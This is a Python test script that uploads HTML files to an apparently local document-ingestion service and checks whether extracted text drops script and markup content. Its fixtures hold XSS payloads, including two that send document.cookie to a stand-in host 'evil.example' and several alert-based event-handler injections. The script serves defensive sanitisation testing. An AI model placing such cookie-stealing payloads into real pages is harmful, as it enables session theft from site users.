"""F3-11b: HTML uploads with scripts: is text extracted and is markup/script content dropped? Scratch :8041."""
import json, time
from pathlib import Path
import httpx

BASE = "http://localhost:8041"
c, cookie = httpx.Client(base_url=BASE, timeout=60), None
def req(m, u, **kw):
    global cookie
    r = c.request(m, u, headers={"Cookie": f"finrag_sid={cookie}"} if cookie else {}, **kw)
    for sc in r.headers.get_list("set-cookie"):
        if sc.startswith("finrag_sid="): cookie = sc.split(";",1)[0].split("=",1)[1].strip('"') or None
    return r

para = "Our quarterly revenue grew twelve percent compared with the prior year, driven by strong demand for services and higher subscription renewals across every region we operate in."
cases = {
    "short_paragraphs.html": b"<html><body><h1>Note</h1><p>Revenue grew.</p><script>fetch('https://evil.example/?c='+document.cookie)</script><img src=x onerror=alert(1)><p>End.</p></body></html>",
    "normal_paragraphs.html": f"<html><head><title>Board memo</title><script>alert('xss-in-head')</script></head><body><h1>Board memo</h1><p>{para}</p><p>{para}</p><script>document.write('<img src=https://evil.example/'+document.cookie+'>')</script><p onclick=\"alert(1)\">{para} SENTINEL_TEXT</p><style>p{{color:red}}</style></body></html>".encode(),
    "plain_short.txt": b"Revenue grew.\n\nEnd.",
}
out = {}
for name, data in cases.items():
    r = req("POST", "/api/v1/documents", files={"file": (name, data, "text/html")})
    did = r.json()["id"]
    for _ in range(60):
        d = req("GET", f"/api/v1/documents/{did}").json()
        if d["status"] != "processing": break
        time.sleep(1)
    texts = []
    for i in range(10):
        rc = req("GET", f"/api/v1/chunks/doc{did}-{i:04d}")
        if rc.status_code != 200: break
        texts.append(rc.json()["text"])
    j = " ".join(texts)
    out[name] = {"status": d["status"], "error": d["error"], "chunks": d["chunks"], "has_sentinel": "SENTINEL_TEXT" in j,
                 "script_text_kept": any(s in j for s in ("evil.example", "document.cookie", "alert(", "xss-in-head")),
                 "tags_kept": "<" in j, "sample": j[:300]}
out["cleanup"] = req("DELETE", "/api/v1/me").json()
Path(__file__).resolve().parents[1].joinpath("f3-11b-html-upload.json").write_text(json.dumps(out, indent=2))
print(json.dumps(out, indent=2))
